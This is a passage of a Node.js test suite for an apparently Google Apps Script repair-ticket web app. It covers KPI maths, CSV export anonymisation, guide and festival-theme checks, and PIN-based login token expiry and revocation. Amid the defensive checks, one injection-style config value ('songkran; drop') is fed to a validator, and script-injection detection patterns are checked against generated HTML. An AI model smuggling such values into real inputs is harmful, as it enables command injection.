  assert.strictEqual(kf.breakdownRate, 3.3, "10 ÷ 300 ไม่ใช่ 10 ÷ 100");

  // เครื่องพังพร้อมกันหลายตัวต้องไม่ทำให้เปอร์เซ็นต์ทะลุ 100
  const sameDay = ["Cut Slot2", "M-A", "M-B"].map((m, i) =>
    mk("S" + i, m, "2026-03-02T00:00:00Z",
       { status: STATUS.DONE, completed_at: "2026-03-05T00:00:00Z" }));   // ตัวละ 72 ชม.
  const ks = kpiSummary(sameDay, 24, { workHours: 100 });
  assert.strictEqual(ks.machineDowntime, 216, "ตัวเศษรวมกันได้มากกว่าเวลาบนปฏิทิน");
  assert.strictEqual(ks.breakdownRate, 72, "216 ÷ 300 = 72% ไม่ใช่ 216%");
  assert.ok(ks.breakdownRate <= 100);

  // ยังไม่ได้โหลดทะเบียน = ไม่คูณ ดีกว่าหารด้วย 0 แล้วได้ Infinity
  sandbox.setMachines([]);
  const kn = kpiSummary(mixed, 24, { workHours: 100 });
  assert.strictEqual(kn.fleet, 1);
  assert.ok(isFinite(kn.breakdownRate));
}

// Export: จำนวนคอลัมน์ต้องตรงกับหัวตาราง และสถานะต้องเป็นค่าเดิม
const xl = sheet1Rows(data);
assert.strictEqual(xl.length, data.length);
xl.forEach((r) => assert.strictEqual(r.length, SHEET1_HEADERS.length, "จำนวนคอลัมน์ต้องตรงกับหัวตาราง"));
assert.strictEqual(xl[0][SHEET1_HEADERS.indexOf("หมายเลขแจ้งซ่อม")], "A1");
assert.strictEqual(xl[0][SHEET1_HEADERS.indexOf("สถานะ")], "ซ่อมแล้ว");
assert.strictEqual(xl[3][SHEET1_HEADERS.indexOf("สถานะ")], "รอซ่อม", "B1 สถานะกำลังซ่อม = ยังไม่ปิด");
// instanceof ใช้ไม่ได้ข้าม realm ของ vm จึงเช็คด้วย toString แทน
const isDate = (v) => Object.prototype.toString.call(v) === "[object Date]";
assert.ok(isDate(xl[0][SHEET1_HEADERS.indexOf("วันที่แจ้ง")]), "วันที่ต้องเป็น Date ให้ Excel จัดรูปแบบได้");
assert.strictEqual(xl[3][SHEET1_HEADERS.indexOf("เวลาซ่อมจบ")], "", "งานที่ยังไม่ปิดต้องเว้นว่าง ไม่ใช่ Invalid Date");

// Export CSV สำหรับ AI: ซ่อนชื่อผู้แจ้งเป็นรหัส (คนเดิม = รหัสเดิม) · แผ่นเดียว · ช่องมีจุลภาค/เครื่องหมายคำพูด/ขึ้นบรรทัดใหม่ต้องไม่ทำให้คอลัมน์เพี้ยน
{
  const T = (id, who, extra) => Object.assign({ ticket_id: id, reporter: who, department: "ผลิต", machine_name: "M-A", created_at: "2026-03-02T12:00:00Z", status: STATUS.DONE, description: "เสียง \"ดัง\", มีควัน\nข้างใน", priority: "สูง" }, extra || {});
  const csv = aiCsv([T("A1", "สมชาย ใจดี"), T("A2", "สมหญิง รักงาน"), T("A3", "สมชาย ใจดี", { parts: "P1 x2\nP2 x1" })]);
  const rows = csv.split("\n");
  assert.strictEqual(rows.length, 4, "หัว + 3 ใบ (ช่องที่มีขึ้นบรรทัดใหม่ถูกยุบเป็นบรรทัดเดียว)");
  assert.ok(!/สมชาย|สมหญิง/.test(csv), "ไม่มีชื่อผู้แจ้งหลุดออกไปในไฟล์");
  const col = SHEET1_HEADERS.indexOf("ผู้แจ้ง"), cut = (r) => r.match(/("([^"]|"")*"|[^,]*)(,|$)/g).map((x) => x.replace(/,$/, "").replace(/^"|"$/g, "").replace(/""/g, '"'));
  const c = rows.slice(1).map(cut);
  assert.ok(c.every((r) => r.length === SHEET1_HEADERS.length + 0 || r.length === SHEET1_HEADERS.length + 1), "จำนวนคอลัมน์คงที่");
  assert.deepStrictEqual([c[0][col], c[1][col], c[2][col]], ["ผู้แจ้ง-01", "ผู้แจ้ง-02", "ผู้แจ้ง-01"], "คนเดิมได้รหัสเดิม คนใหม่ได้รหัสใหม่");
  assert.strictEqual(rows[0].split(",")[col], "ผู้แจ้ง", "หัวคอลัมน์คงเดิม");
  assert.ok(rows[1].includes("2026-03-02"), "วันที่เป็นข้อความอ่านได้ ไม่ใช่ Date object");
  assert.ok(rows[1].includes('"เสียง ""ดัง"", มีควัน ข้างใน"'), "ช่องที่มี , และ \" ถูกครอบด้วยเครื่องหมายคำพูดและ escape ถูก");
  assert.strictEqual(aiCsv([T("B1", "")]).split("\n")[1].split(",")[col], "", "ไม่มีชื่อผู้แจ้ง = เว้นว่าง ไม่ใช่รหัส");
}

// คู่มือการใช้งาน (gas/guide.html): ทุกเมนูต้องมีหัวข้อ · ข้อมูลครบรูปแบบ · ตัวเลขสำคัญตรงกับโค้ดจริง · เนื้อหาไม่หลุดเป็น HTML
{
  const guideJs = fs.readFileSync("gas/guide.html", "utf8").replace(/^[\s\S]*?<script>/, "").replace(/<\/script>\s*$/, "");
  vm.runInContext(guideJs + "\nthis.guideFns = { GUIDE, GUIDE_ROLES, GUIDE_FOR, guideHtml, guideRoleOf };", sandbox);
  const G = JSON.parse(JSON.stringify({ GUIDE: sandbox.guideFns.GUIDE, ROLES: sandbox.guideFns.GUIDE_ROLES, FOR: sandbox.guideFns.GUIDE_FOR }));
  const idx = fs.readFileSync("gas/index.html", "utf8"), appSrc = fs.readFileSync("gas/app.html", "utf8"), codeSrc = fs.readFileSync("gas/Code.gs", "utf8");
  const ids = G.GUIDE.map((x) => x.id), roleKeys = G.ROLES.map((r) => r[0]);

  // เพิ่มเมนูใหม่แต่ลืมเขียนคู่มือ = ไม่ผ่านตรงนี้
  const tabs = [...new Set([...idx.matchAll(/data-tab="(\w+)"/g)].map((m) => m[1]))].filter((t) => t !== "guide");
  tabs.forEach((t) => assert.ok(ids.includes(G.FOR[t] || t), "เมนู " + t + " ไม่มีหัวข้อในคู่มือ (เพิ่มใน GUIDE ใน gas/guide.html)"));
  ["plant", "stock"].forEach((t) => assert.ok(ids.includes(t), "ลิงก์ระบบอื่น " + t + " ไม่มีหัวข้อในคู่มือ"));
  assert.ok(/id="navPlant"/.test(idx) && /id="navStock"/.test(idx), "ลิงก์ผังโรงงาน/Stock ยังมีในเมนู");
  Object.keys(G.FOR).forEach((k) => assert.ok(ids.includes(G.FOR[k]), "GUIDE_FOR ชี้หัวข้อที่ไม่มี: " + k));
  const engViews = [...idx.matchAll(/data-engview="(\w+)"/g)].map((m) => m[1]);
  assert.ok(engViews.includes("kz") && ids.includes("eng-kz"), "หน้าติดตาม Kaizen ต้องมีหัวข้อคู่มือของตัวเอง");

  assert.strictEqual(new Set(ids).size, ids.length, "id หัวข้อคู่มือซ้ำ");
  G.GUIDE.forEach((sec) => {
    assert.ok(sec.title && (sec.intro || (sec.items && sec.items.length)), "หัวข้อไม่มีเนื้อหา: " + sec.id);
    assert.ok(sec.roles.length && sec.roles.every((r) => roleKeys.includes(r)), "บทบาทไม่รู้จักใน " + sec.id);
    (sec.items || []).forEach((it) => assert.ok(Array.isArray(it) && it.length === 2 && it[0].trim() && it[1].trim(), "รายการไม่ครบ [ชื่อ, คำอธิบาย] ใน " + sec.id + ": " + JSON.stringify(it)));
    ["steps", "rules", "tips"].forEach((k) => (sec[k] || []).forEach((x) => assert.ok(typeof x === "string" && x.trim(), k + " ว่างใน " + sec.id)));
  });
  roleKeys.forEach((r) => assert.ok(G.GUIDE.some((s) => s.roles.includes(r)), "บทบาท " + r + " ไม่มีหัวข้อเลย"));
  const pubOk = ["start", "roles", "create", "list", "ticket", "feedback", "plant", "notify", "glossary", "faq"];
  G.GUIDE.filter((s) => s.roles.includes("pub")).forEach((s) => assert.ok(pubOk.includes(s.id), "ผู้ไม่ล็อกอินไม่ควรถูกชี้ไปหัวข้อที่ต้องล็อกอิน: " + s.id));
  assert.strictEqual(G.GUIDE.find((s) => s.id === "admin").roles.join(), "admin", "ตั้งค่าระบบเป็นของแอดมินอย่างเดียว");

  // ตัวเลขที่คู่มือบอกต้องตรงกับโค้ดจริง (ถ้าแก้ค่าในโค้ด คู่มือต้องตามแก้)
  const text = JSON.stringify(G.GUIDE);
  const pri = [...codeSrc.matchAll(/\{ key: '([^']+)',\s+hours: (\d+)/g)].map((m) => [m[1], m[2]]);
  assert.strictEqual(pri.length, 4, "อ่าน PRIORITIES จาก Code.gs ไม่ได้");
  pri.forEach(([k, h]) => assert.ok(text.includes(k + " " + h + " ชม.") || text.includes(k + " " + h + " "), "คู่มือไม่ตรง SLA " + k + " " + h));
  assert.ok(/MAX_FAILURES = 5;/.test(codeSrc) && /LOCK_MINUTES = 15;/.test(codeSrc) && text.includes("ครบ 5 ครั้ง") && text.includes("15 นาที"), "คู่มือเรื่องล็อก PIN ไม่ตรงโค้ด");
  const enumsOf = (name) => (codeSrc.match(new RegExp(name + ": \\[([^\\]]+)\\]"))[1].match(/'[^']+'/g) || []).map((x) => x.slice(1, -1));
  enumsOf("status").concat(enumsOf("pstatus"), enumsOf("types")).forEach((v) => assert.ok(text.includes(v.replace(/[()]/g, "").slice(0, 8)), "คู่มืองานวิศวกรไม่พูดถึง: " + v));

  // วาดหน้า: ทุกหัวข้ออยู่ในหน้า · ไม่มีสคริปต์ · มีชิปครบทุกบทบาท
  const html = sandbox.guideFns.guideHtml();
  ids.forEach((id) => assert.ok(html.includes('id="gd-' + id + '"'), "หน้าคู่มือไม่มีหัวข้อ " + id));
  assert.ok(!/<script|onerror=|javascript:/i.test(html), "คู่มือต้องไม่มีสคริปต์");
  roleKeys.forEach((r) => assert.ok(html.includes('data-gdrole="' + r + '"')));
  assert.ok(html.includes('data-gdrole=""') && /id="guideQ"/.test(html), "มีชิป ทั้งหมด และช่องค้นหา");
  assert.ok(!/<\/?(div|span|b|i|ul|li)\b/.test(text), "เนื้อหาคู่มือต้องเป็นข้อความล้วน ไม่ใส่ HTML");
  const R = sandbox.guideFns.guideRoleOf;
  assert.deepStrictEqual(["TECH", "MT", "LEAD", "ENG", "ADMIN", "TV"].map((r) => R({ role: r })).concat([R(null)]), ["tech", "tech", "lead", "eng", "admin", "tv", "pub"]);

  // เชื่อมเข้าหน้าเว็บ
  assert.ok(/<\?!= include\("app"\) \?>\s*<\?!= include\("guide"\) \?>/.test(idx), "include(guide) ต้องอยู่หลัง include(app)");
  assert.ok(/id="guideBody"/.test(idx) && /id="tab-guide"/.test(idx) && /id="guideHelp"/.test(idx), "markup คู่มือใน index.html");
  assert.ok(/if \(name === "guide"\) openGuideTab\(\)/.test(appSrc) && /guide:\s+\["คู่มือการใช้งาน"/.test(appSrc), "showTab/PAGE ต้องรู้จักหน้า guide");
  assert.ok(!/NEED_LOGIN = \[[^\]]*"guide"/.test(appSrc), "คู่มือเปิดได้โดยไม่ต้องล็อกอิน");
  assert.ok(/guideHelp"\)\?\.addEventListener\("click", \(\) => guideOpen\(currentTab\)\)/.test(appSrc), "ปุ่ม ? เปิดคู่มือตามหน้าปัจจุบัน");
  // HtmlService ตัดข้อความหลังสแลชสองตัวทั้งบรรทัด
  assert.ok(!/(^|[^:"'`\\])\/\/.*/m.test(guideJs), "guide.html มีสแลชสองตัวติดกันนอกคอมเมนต์");
}

// ธีมเทศกาล (gas/festival.html): วันที่ถูกต้อง · ลำดับความสำคัญ · สวิตช์ปิดทุกชั้น · ทุกชุดสีอ่านออก (ตัวหนังสือขาว ≥ 4.5:1) · ผูกกับหน้าเว็บ/ชีตตั้งค่า
{
  const fsrc = fs.readFileSync("gas/festival.html", "utf8");
  const css = fsrc.match(/<style>([\s\S]*?)<\/style>/)[1], js = fsrc.match(/<script>([\s\S]*?)<\/script>/)[1];
  const F = new Function(js.slice(0, js.indexOf("const festDay")) + "\nreturn { FEST, FEST_LUNAR, FEST_LUNAR_UNTIL, FEST_HAT, festPick, festResolve };")();
  const pick = (d) => (F.festPick(d) || {}).id || null;

  // วันที่คงที่ (รวมช่วงข้ามปี) และตามจันทรคติ
  assert.strictEqual(pick("2026-04-12"), "songkran"); assert.strictEqual(pick("2026-04-16"), "songkran");
  assert.strictEqual(pick("2026-04-11"), null); assert.strictEqual(pick("2026-04-17"), null);
  assert.deepStrictEqual(["2026-12-30", "2026-12-31", "2027-01-01", "2027-01-02"].map(pick), ["newyear", "newyear", "newyear", "newyear"], "ปีใหม่ข้ามปี");
  assert.strictEqual(pick("2027-01-03"), null);
  assert.deepStrictEqual(["2026-05-01", "2026-08-12", "2026-10-23", "2026-10-31", "2026-12-05", "2026-12-25", "2026-02-14"].map(pick), ["labour", "mother", "piya", "halloween", "father", "christmas", "valentine"]);
  assert.strictEqual(pick("2026-02-17"), "cny"); assert.strictEqual(pick("2026-02-19"), "cny"); assert.strictEqual(pick("2026-02-20"), null);
  assert.strictEqual(pick("2029-02-13"), "cny", "ตรุษจีนชนะวาเลนไทน์เมื่อวันซ้อนกัน (2029)");
  assert.deepStrictEqual(["2026-03-03", "2026-06-01", "2026-07-30", "2027-07-19", "2026-11-24", "2027-11-14"].map(pick), ["makha", "visakha", "asahna", "asahna", "loy", "loy"]);
  assert.strictEqual(pick("2026-06-15"), null, "วันธรรมดาไม่มีธีม");
  assert.strictEqual(pick("2028-03-01"), null, "ปีที่ยังไม่มีตารางจันทรคติ = ไม่ขึ้นธีมกลุ่มนั้น (ไม่เดา)");
  assert.strictEqual(pick("2028-04-14"), "songkran", "วันคงที่ยังทำงานทุกปี");

  // สวิตช์: ปิดที่ชีต · ปิดเฉพาะเครื่อง · จอทีวี = ไม่ขึ้นเสมอ แม้มีรหัสบังคับ
  const R = (o) => (F.festResolve(Object.assign({ day: "2026-04-14", on: true, off: false, tv: false, force: "" }, o)) || {}).id || null;
  assert.strictEqual(R({}), "songkran");
  assert.strictEqual(R({ on: false }), null, "แอดมินปิดทั้งระบบ");
  assert.strictEqual(R({ on: false, force: "loy" }), null, "ปิดทั้งระบบแล้ว รหัสทดสอบก็ไม่มีผล");
  assert.strictEqual(R({ off: true }), null, "ผู้ใช้ปิดเฉพาะเครื่อง");
  assert.strictEqual(R({ tv: true }), null, "จอทีวีไม่ครอบธีม");
  assert.strictEqual(R({ day: "2026-06-15", force: "loy" }), "loy", "รหัสบังคับใช้ทดสอบนอกช่วงวันได้");
  assert.strictEqual(R({ day: "2026-06-15", force: "ไม่มีรหัสนี้" }), null, "รหัสที่ไม่รู้จักถูกเมิน");

  // ตารางไม่ผิดรูป
  const ids = F.FEST.map((f) => f.id);
  assert.strictEqual(new Set(ids).size, ids.length);
  F.FEST.forEach((f) => { assert.ok(f.name && f.greet, f.id + " ไม่มีชื่อ/คำอวยพร"); assert.ok(f.fixed || F.FEST_LUNAR[f.id], f.id + " ไม่มีช่วงวันที่"); });
  const mdOk = /^(0[1-9]|1[0-2])-(0[1-9]|[12]\d|3[01])$/;
  F.FEST.filter((f) => f.fixed).forEach((f) => f.fixed.forEach((d) => assert.ok(mdOk.test(d), f.id + " วันที่ผิดรูป " + d)));
  Object.keys(F.FEST_LUNAR).forEach((id) => Object.keys(F.FEST_LUNAR[id]).forEach((y) => {
    const [a, b] = F.FEST_LUNAR[id][y];
    assert.ok(mdOk.test(a) && mdOk.test(b) && a <= b, id + " " + y + " ช่วงวันที่ผิด");   /* ตารางจันทรคติไม่ข้ามปี */
  }));
  const maxYear = (id) => Math.max(...Object.keys(F.FEST_LUNAR[id]).map(Number));
  assert.strictEqual(maxYear("cny"), 2030);
  ["makha", "visakha", "asahna", "loy"].forEach((id) => assert.strictEqual(maxYear(id), F.FEST_LUNAR_UNTIL, id + " ปีสุดท้ายต้องตรง FEST_LUNAR_UNTIL"));
  F.FEST.filter((f) => !f.fixed && f.id !== "cny").forEach((f) => assert.ok([2026, 2027].every((y) => F.FEST_LUNAR[f.id][y]), f.id + " ต้องมีปี 2026 และ 2027"));
  assert.ok(!ids.some((i) => /birthday|king|queen|chakri/i.test(i)), "ไม่ใส่ธีมวันเฉลิมพระชนมพรรษา (ตกลงไว้)");

  // ไอคอนเล็กบนโลโก้ ("หมวก" ตามเทศกาล): ทุกเทศกาลมี ยกเว้นวันปิยมหาราช (ไม่ใส่ของตกแต่งตามที่ตกลงไว้) · เป็น SVG ล้วน ไม่มีสคริปต์/ลิงก์ภายนอก
  ids.forEach((id) => { if (id !== "piya") assert.ok(F.FEST_HAT[id], id + " ไม่มีไอคอนบนโลโก้"); });
  assert.ok(!F.FEST_HAT.piya, "วันปิยมหาราชไม่ใส่ไอคอนตกแต่ง");
  Object.keys(F.FEST_HAT).forEach((id) => { assert.ok(ids.includes(id), "ไอคอนของเทศกาลที่ไม่มี: " + id); assert.ok(/^<svg viewBox="0 0 24 24"[^>]*>[^]*<\/svg>$/.test(F.FEST_HAT[id]) && !/<script|href=|onload|http/i.test(F.FEST_HAT[id]), id + " SVG ต้องเรียบง่ายและไม่มีสคริปต์/ลิงก์"); });
  assert.ok(/id="festHat"[^>]*class="fest-hat"[^>]*aria-hidden="true"[^>]*hidden|class="fest-hat"[^>]*id="festHat"/.test(fs.readFileSync("gas/index.html", "utf8")) && /\.logo-chip \{[^}]*position: relative/.test(fs.readFileSync("gas/styles.html", "utf8")), "ไอคอนอยู่ในกล่องโลโก้ ซ่อนไว้ก่อน และไม่ให้เครื่องอ่านจอพูดถึง");

  // ทุกชุดสี: ตัวหนังสือขาวอ่านออก (WCAG AA) — brand/brand-2 ≥ 4.5 (ปุ่ม, เมนูที่เลือก) · brand-dark ≥ 7 (แถบอวยพร)
  const vars = {};
  css.replace(/\/\*[^]*?\*\//g, "").split("}").forEach((rule) => {
    const m = rule.match(/^\s*((?:html\[data-fest="[a-z]+"\](?:,\s*)?)+)\s*\{([^]*)$/);
    if (!m) return;
    const sel = [...m[1].matchAll(/data-fest="([a-z]+)"/g)].map((x) => x[1]);
    sel.forEach((id) => [...m[2].matchAll(/(--[a-z0-9-]+):\s*([^;]+);/g)].forEach((v) => { (vars[id] = vars[id] || {})[v[1]] = v[2].trim(); }));
  });
  const lum = (h) => { const c = [1, 3, 5].map((i) => parseInt(h.slice(i, i + 2), 16) / 255).map((v) => (v <= 0.03928 ? v / 12.92 : Math.pow((v + 0.055) / 1.055, 2.4))); return 0.2126 * c[0] + 0.7152 * c[1] + 0.0722 * c[2]; };
  const vsWhite = (h) => 1.05 / (lum(h) + 0.05);
  ids.forEach((id) => {
    const v = vars[id];
    assert.ok(v && ["--brand", "--brand-dark", "--brand-2", "--brand-glow", "--side-a", "--side-b", "--side-hover", "--brand-shadow", "--brand-ring"].every((k) => v[k]), id + " ชุดสีไม่ครบ");
    assert.ok(vsWhite(v["--brand"]) >= 4.5, id + " --brand ตัวหนังสือขาวไม่ผ่าน " + vsWhite(v["--brand"]).toFixed(2));
    assert.ok(vsWhite(v["--brand-2"]) >= 4.5, id + " --brand-2 (ปลายเมนูที่เลือก) ไม่ผ่าน " + vsWhite(v["--brand-2"]).toFixed(2));
    assert.ok(vsWhite(v["--brand-dark"]) >= 7, id + " --brand-dark (แถบอวยพร) ไม่ผ่าน " + vsWhite(v["--brand-dark"]).toFixed(2));
    ["--side-a", "--side-b"].forEach((k) => assert.ok((lum("#c2d4c9") + 0.05) / (lum(v[k]) + 0.05) >= 7, id + " " + k + " ตัวหนังสือเมนู (#c2d4c9) อ่านไม่ออกพอบนพื้นนี้"));
  });

  // ผูกกับหน้าเว็บและชีตตั้งค่า
  const idx = fs.readFileSync("gas/index.html", "utf8"), codeSrc = fs.readFileSync("gas/Code.gs", "utf8"), sty = fs.readFileSync("gas/styles.html", "utf8");
  assert.ok(/<\?!= include\("guide"\) \?>\s*<\?!= include\("festival"\) \?>/.test(idx), "include(festival) อยู่หลัง guide");
  assert.ok(/data-fest-on="<\?= festOn \?>" data-fest-force="<\?= festForce \?>"/.test(idx), "ค่าสวิตช์ส่งทาง template (ใช้ได้ก่อนล็อกอิน)");
  assert.ok(/id="festBar"[^>]*role="status"[^>]*hidden/.test(idx) && /id="festX"/.test(idx) && /id="festBtn"[^>]*hidden/.test(idx), "แถบอวยพรและปุ่มธีมต้องซ่อนไว้ก่อนจนกว่าจะมีเทศกาล");
  assert.ok(/t\.festOn = String\(cfg_\('ธีมเทศกาล', 'ใช่'\)\)/.test(codeSrc) && /t\.festForce = \/\^\[a-z\]\{2,12\}\$\//.test(codeSrc), "doGet ส่งค่าสวิตช์ และรหัสทดสอบต้องผ่านรูปแบบตายตัว");
  const gas = {}; vm.runInNewContext(codeSrc, gas);
  const defs = gas.configDefaults_(), def = (k) => defs.find((r) => r[0] === k);
  assert.ok(def("ธีมเทศกาล") && def("ธีมเทศกาล")[1] === "ใช่", "ค่าเริ่มต้น = เปิด");
  assert.strictEqual(gas.cfgKind_("ธีมเทศกาล", "ใช่"), "yn", "หน้าตั้งค่าระบบแสดงเป็นตัวเลือก ใช่/ไม่");
  // ค่าทดสอบเป็น Dropdown: ตัวเลือกต้องตรงกับรายการเทศกาลจริง · เซิร์ฟเวอร์รับเฉพาะค่าในรายการ
  assert.ok(def("ธีมเทศกาลทดสอบ") && def("ธีมเทศกาลทดสอบ")[1] === "");
  assert.strictEqual(gas.cfgKind_("ธีมเทศกาลทดสอบ", ""), "enum");
  const enumVals = gas.CFG_ENUMS["ธีมเทศกาลทดสอบ"].map((o) => o[0]);
  assert.strictEqual(enumVals[0], "", "ตัวเลือกแรก = ตามวันจริง (ไม่บังคับ)");
  assert.deepStrictEqual(JSON.parse(JSON.stringify(enumVals.slice(1))).sort(), ids.slice().sort(), "ตัวเลือก Dropdown ต้องตรงกับรหัสเทศกาลใน festival.html ทุกตัว");
  gas.CFG_ENUMS["ธีมเทศกาลทดสอบ"].forEach((o) => assert.ok(o[1] && o[1].trim(), "ตัวเลือก " + o[0] + " ไม่มีชื่อไทย"));
  const itEnum = { key: "ธีมเทศกาลทดสอบ", kind: "enum", opts: gas.CFG_ENUMS["ธีมเทศกาลทดสอบ"] };
  assert.strictEqual(gas.cfgCheck_(itEnum, "songkran"), "songkran");
  assert.strictEqual(gas.cfgCheck_(itEnum, ""), "", "ว่าง = ตามวันจริง");
  assert.throws(() => gas.cfgCheck_(itEnum, "songkran; drop"), /ต้องเลือกจากรายการ/);
  assert.throws(() => gas.cfgCheck_(itEnum, "ไม่มีรหัสนี้"), /ต้องเลือกจากรายการ/);
  assert.ok(/it\.kind === "enum"/.test(fs.readFileSync("gas/app.html", "utf8")), "หน้าตั้งค่าระบบวาด Dropdown สำหรับชนิด enum");
  assert.ok(def("ธีมเทศกาล")[2].includes(String(F.FEST_LUNAR_UNTIL)) && def("ธีมเทศกาล")[2].includes("2030"), "คำอธิบายบอกปีสุดท้ายของตาราง ให้แอดมินรู้ว่าต้องเติมเมื่อไร");
  assert.ok(/var\(--side-a, #0d1f17\)/.test(sty) && /var\(--brand-2, #07b45b\)/.test(sty) && /var\(--side-hover,/.test(sty), "เมนูซ้ายอ่านสีจากตัวแปรธีม และมีค่าเดิมเป็นค่าสำรอง");
  assert.ok(!/(^|[^:"'`\\])\/\/.*/m.test(js), "festival.html มีสแลชสองตัวติดกันนอกคอมเมนต์");
  const gtxt = fs.readFileSync("gas/guide.html", "utf8");
  assert.ok(gtxt.includes("ธีมเทศกาลทดสอบ") && gtxt.includes("ปุ่ม ‘🎨 ธีม’"), "คู่มือต้องอธิบายธีมเทศกาลและวิธีปิด");
}

// จำอีเมล + ค้างล็อกอิน: อายุ token ตามค่า "วันค้างล็อกอิน" · รีเซ็ต PIN ตัดทุกเครื่อง · TV ไม่เกี่ยว · หน้าเว็บกู้เซสชันและล้างตอนออก
{
  const nodeCrypto = require("crypto");
  const codeSrc = fs.readFileSync("gas/Code.gs", "utf8");
  const g = {}; vm.runInNewContext(codeSrc, g);
  g.Utilities = {
    Charset: { UTF_8: "utf8" }, DigestAlgorithm: { SHA_256: "sha256" },
    computeHmacSha256Signature: (m, k) => Array.from(nodeCrypto.createHmac("sha256", k).update(String(m)).digest(), (b) => (b > 127 ? b - 256 : b)),
    computeDigest: (alg, text) => Array.from(nodeCrypto.createHash("sha256").update(String(text), "utf8").digest(), (b) => (b > 127 ? b - 256 : b)),
    base64EncodeWebSafe: (str) => Buffer.from(str, "utf8").toString("base64").replace(/\+/g, "-").replace(/\//g, "_"),
    base64DecodeWebSafe: (b) => Array.from(Buffer.from(b.replace(/-/g, "+").replace(/_/g, "/"), "base64")),
    newBlob: (bytes) => ({ getDataAsString: () => Buffer.from(bytes).toString("utf8") }),
    getUuid: () => "00000000-0000-0000-0000-000000000000", sleep: () => {}
  };
  g.prop_ = () => "secret"; g.writeAudit_ = () => {};
  const SALT = "abcd1234", PIN = "246801";
  const rows = [["อีเมล", "ชื่อ", "บทบาท", "ใช้งาน", "PIN", "SALT", "FAILED", "LOCKED", "รูป", "ชื่อเดิม", "สถานี"],
    ["eng@x", "วิศวกร", "ENG", true, g.hashPin_(PIN, SALT), SALT, 0, "", "", "", ""],
    ["tv@x", "จอ", "TV", true, g.hashPin_(PIN, SALT), SALT, 0, "", "", "", ""]];
  g.sheet_ = () => ({ getDataRange: () => ({ getValues: () => rows }), getRange: (r, c, h, w) => ({ setValues: (v) => { for (let j = 0; j < w; j++) rows[r - 1][c - 1 + j] = v[0][j]; } }) });
  let days = 14; g.cfg_ = (k, d) => (k === "วันค้างล็อกอิน" ? days : d);
  const payload = (tok) => JSON.parse(Buffer.from(tok.split(".")[0].replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8"));
  const hrs = (tok) => (payload(tok).x - Date.now()) / 3600e3;

  // อายุ token
  const plain = g.apiLogin("eng@x", PIN), kept = g.apiLogin("eng@x", PIN, true);
  assert.ok(Math.abs(hrs(plain.token) - 8) < 0.1 && plain.expiresInHours === 8 && !plain.kept, "ไม่ติ๊ก = 8 ชม. เหมือนเดิม");
  assert.ok(Math.abs(hrs(kept.token) - 14 * 24) < 0.1 && kept.expiresInHours === 336 && kept.kept === true, "ติ๊กค้างล็อกอิน = 14 วัน");
  days = 200; assert.ok(Math.abs(hrs(g.apiLogin("eng@x", PIN, true).token) - 90 * 24) < 0.1, "เพดาน 90 วัน แม้ตั้งค่าเกิน");
  days = 0; const off = g.apiLogin("eng@x", PIN, true); assert.ok(Math.abs(hrs(off.token) - 8) < 0.1 && !off.kept, "ตั้ง 0 = ปิดฟีเจอร์ ติ๊กแล้วก็ได้ 8 ชม.");
  days = "abc"; assert.ok(Math.abs(hrs(g.apiLogin("eng@x", PIN, true).token) - 14 * 24) < 0.1, "ค่าเพี้ยน = ใช้ 14 วัน ไม่ใช่ NaN");
  days = 14;
  const tvKept = g.apiLogin("tv@x", PIN, true);
  assert.ok(Math.abs(hrs(tvKept.token) - 30 * 24) < 0.1 && !tvKept.kept, "บัญชี TV ใช้กติกา 30 วันของตัวเอง ไม่ใช่ค้างล็อกอิน");
  assert.throws(() => g.apiLogin("eng@x", "000000", true), /PIN ไม่ถูกต้อง/, "ติ๊กค้างล็อกอินไม่ได้ข้ามการตรวจ PIN");
  assert.strictEqual(g.apiLogin("eng@x", PIN, "true").kept, undefined, "รับเฉพาะ true จริง (ไม่รับข้อความ)");

  // ลายนิ้วมือ PIN: ผูกกับ salt — รีเซ็ต/เปลี่ยน PIN แล้ว token ที่ค้างไว้ทุกเครื่องใช้ไม่ได้
  const fpNow = g.pinFp_(SALT);
  assert.ok(/^[0-9a-f]{10}$/.test(fpNow) && g.pinFp_("") === "" && g.pinFp_("other") !== fpNow);
  assert.strictEqual(payload(kept.token).s, fpNow, "token ที่ออกหลังล็อกอินพกลายนิ้วมือ salt");
  const live = { "eng@x": { name: "วิศวกร", role: "ENG", station: "", perms: "", active: true, fp: fpNow } };
  g.usersNow_ = () => live;
  assert.strictEqual(g.requireAuth_(kept.token, "LEAD").email, "eng@x");
  assert.strictEqual(g.verify_(kept.token), true);
  live["eng@x"].fp = g.pinFp_("newsalt");
  assert.throws(() => g.requireAuth_(kept.token), /PIN ของบัญชีนี้ถูกเปลี่ยน|เข้าสู่ระบบใหม่/, "เปลี่ยน PIN แล้ว token เดิมต้องตกทันที");
  assert.strictEqual(g.verify_(kept.token), false);
  live["eng@x"].fp = "";                                         // resetPin ล้าง salt
  assert.throws(() => g.requireAuth_(kept.token), /เข้าสู่ระบบใหม่/, "รีเซ็ต PIN (salt ว่าง) ก็ตัด");
  const legacy = g.signUser_({ email: "eng@x", name: "เก่า", role: "ENG" }, 0);
  assert.strictEqual(g.requireAuth_(legacy).email, "eng@x", "token เก่าที่ไม่มีลายนิ้วมือ (ออกก่อนอัปเดต) ยังใช้ได้จนหมดอายุ");
  live["eng@x"].fp = fpNow; live["eng@x"].active = false;
  assert.throws(() => g.requireAuth_(kept.token), /ปิดใช้งาน/, "ปิดบัญชีแล้วตัดทันทีแม้ token ยังไม่หมดอายุ");

  // usersNow_ ส่งแค่ลายนิ้วมือ ไม่ส่ง salt/PIN ออกไป
  g.readSheet_ = () => [{ "อีเมล": "eng@x", "ชื่อ-นามสกุล": "วิศวกร", "บทบาท": "ENG", "ใช้งาน": true, "SALT": SALT, "PIN": "HASHED" }];
  g.CacheService = { getScriptCache: () => ({ get: () => null, put: () => {} }) };
  const un = g.usersNow_();
  assert.strictEqual(un["eng@x"].fp, fpNow);
  assert.ok(!JSON.stringify(un).includes(SALT) && !JSON.stringify(un).includes("HASHED"), "salt/PIN ห้ามหลุดเข้าแคชหรือคำตอบ");
  // ตั้ง PIN ครั้งแรก: token ต้องพกลายนิ้วมือของ salt ใหม่ (ไม่งั้นรีเซ็ตครั้งต่อไปไม่ตัด)
  rows[1][4] = ""; rows[1][5] = "";
  const first = g.apiLogin("eng@x", "135792", true);
  assert.ok(first.firstTime && first.kept && payload(first.token).s === g.pinFp_(rows[1][5]) && payload(first.token).s !== "", "ตั้ง PIN ครั้งแรกก็ค้างล็อกอินได้ และผูกกับ salt ใหม่");

  // ค่าตั้งต้น/ช่วงค่า/หน้าตั้งค่า
